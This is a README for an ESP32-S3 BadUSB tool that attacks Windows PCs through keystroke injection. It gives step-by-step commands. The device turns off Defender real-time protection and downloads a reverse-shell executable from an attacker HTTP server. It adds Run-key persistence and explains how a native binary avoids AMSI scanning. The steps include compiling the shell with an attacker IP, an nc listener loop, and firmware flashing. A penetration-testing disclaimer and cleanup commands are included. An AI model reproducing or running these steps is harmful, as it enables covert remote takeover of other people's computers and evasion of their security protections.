

```markdown
# ESP32BadUSB

## What it is

ESP32-S3 BadUSB payload for physical penetration testing on Windows 10/11. No SD card and no admin required. It disables Defender Real-Time Protection via GUI navigation, drops a native Windows reverse shell (`shell2.exe`), and installs user-level reboot persistence via the registry Run key.

## How it works

1. **Phase 1:** Enumerates as a USB HID keyboard, opens `windowsdefender://threatsettings/` via `Win+R`, presses Space to disable Real-Time Protection, navigates UAC with `Alt+Tab`/arrows, and closes the window.
2. **Phase 2:** Opens PowerShell, downloads `shell2.exe` from the operator HTTP server into `%APPDATA%\Microsoft\`, sets `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Update` to point to it, kills any old `shell` process, and starts the new binary hidden.
3. **Why `.exe` instead of PowerShell:** Windows re-enables RTP on reboot and AMSI blocks `.ps1` files at logon. AMSI does not scan native PE binaries, so `shell2.exe` survives reboot without admin rights or exclusions. It reconnects every 2 seconds and spawns a persistent hidden `cmd.exe`.

## How to make it work

### 1. Clone the repository

```bash
git clone https://github.com/ArtOfAnarchism/ESP32BadUSB.git
cd ESP32BadUSB
```

### 2. Compile the native reverse shell payload

Put `shell.c` in your `badusb` folder, replace `172.16.0.4` with your attacker IP, then cross-compile:

```bash
cd badusb
x86_64-w64-mingw32-gcc shell.c -o shell2.exe -lws2_32 -mwindows -s
```

### 3. Serve the payload and start the listener

Serve `shell2.exe` from the `badusb` folder (Terminal 1):

```bash
cd badusb && python3 -m http.server 8000
```

Start the looping listener (Terminal 2):

```bash
while true; do nc -lvnp 4444; done
```

### 4. Find the ESP32-S3 serial port

```bash
pio device list
```

### 5. Configure and flash the firmware

Replace `172.16.0.4` in `src/main.cpp` with your actual attacker IP. Choose the layout matching the target:

**US QWERTY**
```bash
pio run -e esp32s3_us -t clean && pio run -e esp32s3_us -t upload --upload-port /dev/ttyACM0
```

**French AZERTY (legacy)**
```bash
pio run -e esp32s3_fr_legacy -t clean && pio run -e esp32s3_fr_legacy -t upload --upload-port /dev/ttyACM0
```

**French AZERTY (standard environment; currently uses the legacy mapping)**
```bash
pio run -e esp32s3_fr_standard -t clean && pio run -e esp32s3_fr_standard -t upload --upload-port /dev/ttyACM0
```

> **Note:** French AZERTY Standard (AFNOR NF Z71-300) is not fully working at the moment—`esp32s3_fr_standard` currently falls back to legacy AZERTY and may produce incorrect digits/punctuation on true AFNOR machines.

Replace `/dev/ttyACM0` with the port shown by `pio device list`.

### 6. Execute

1. Unplug the ESP32-S3 from your machine and plug it into the target Windows PC.
2. Do not touch the keyboard or mouse; the script types automatically.
3. Wait ~40–45 seconds for Phase 1 and Phase 2 to complete.
4. Watch the listener terminal for the incoming connection.
5. After a reboot, log in to Windows and wait ~10–30 seconds; the Run key relaunches `shell2.exe` and reconnects automatically.

### 7. Cleanup on target

Run these one at a time in PowerShell:

```powershell
Stop-Process -Name shell2 -Force -ErrorAction SilentlyContinue
```

```powershell
Stop-Process -Name shell -Force -ErrorAction SilentlyContinue
```

```powershell
Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'Update' -ErrorAction SilentlyContinue
```

```powershell
Remove-Item "$env:APPDATA\Microsoft\shell2.exe" -Force -ErrorAction SilentlyContinue
```

```powershell
Remove-Item "$env:APPDATA\Microsoft\shell.exe" -Force -ErrorAction SilentlyContinue
```

```powershell
certutil -urlcache * delete
```

### 8. Build artifacts

After a successful build, the firmware files are located in:

```text
.pio/build/<environment>/firmware.bin
```

## Legal Disclaimer

This project is provided strictly for **educational and authorized testing purposes only**.

By using this software, you agree that:

- You will only run this on devices and networks **you own**, or **have explicit written permission** to test.
- Unauthorized access to computer systems is **illegal** under laws such as the **Computer Fraud and Abuse Act (CFAA)** in the United States, the **Computer Misuse Act** in the UK, and equivalent legislation in most other countries.
- Using this tool against systems without consent may result in **criminal charges, civil liability, and other legal consequences**.
- The author(s) of this repository **assume no liability** and are **not responsible** for any misuse or damage caused by this tool.

**Use responsibly. You are solely responsible for your actions.**
```
